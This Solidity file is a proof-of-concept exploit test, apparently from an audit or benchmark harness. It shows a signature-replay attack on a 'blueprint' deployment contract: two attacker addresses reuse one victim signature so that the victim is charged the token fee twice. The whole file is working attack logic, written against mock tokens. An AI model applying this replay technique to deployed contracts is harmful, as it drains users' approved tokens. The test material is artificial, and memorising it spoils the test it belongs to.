// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_102_L02_r1 is ExhibitHarness {
    uint256 private constant COST = 100e18;
    uint256 private constant VICTIM_PK = 0xA11CE;

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), COST);
    }

    function _fundAndApproveVictim(address victim) private {
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createPickedDeployment(address victim) private returns (bytes32 requestID) {
        vm.prank(victim);
        requestID = blueprint.createProjectIDAndDeploymentRequest(
            projectId, "base64Proposal", "serverURL"
        );

        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(projectId, requestID);
    }

    function _signUpdate(uint256 pk, string memory config) private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(
            projectId, config, "app.crestal.network"
        );
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        return abi.encodePacked(r, s, v);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        address victim = vm.addr(VICTIM_PK);
        address attackerA = address(0xA11CE1);
        address attackerB = address(0xB0B);

        _victim(victim);
        _attacker(attackerA);
        _attacker(attackerB);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _setupPayment();
        _fundAndApproveVictim(victim);

        bytes32 requestID = _createPickedDeployment(victim);
        string memory config = "updated-config";
        bytes memory signature = _signUpdate(VICTIM_PK, config);

        uint256 beforeBalance = mockToken.balanceOf(victim);

        vm.prank(attackerA);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), projectId, requestID, config, signature
        );

        vm.prank(attackerB);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), projectId, requestID, config, signature
        );

        uint256 afterBalance = mockToken.balanceOf(victim);
        assertEq(beforeBalance - afterBalance, 2 * COST, "signature replay did not charge twice");
    }
}
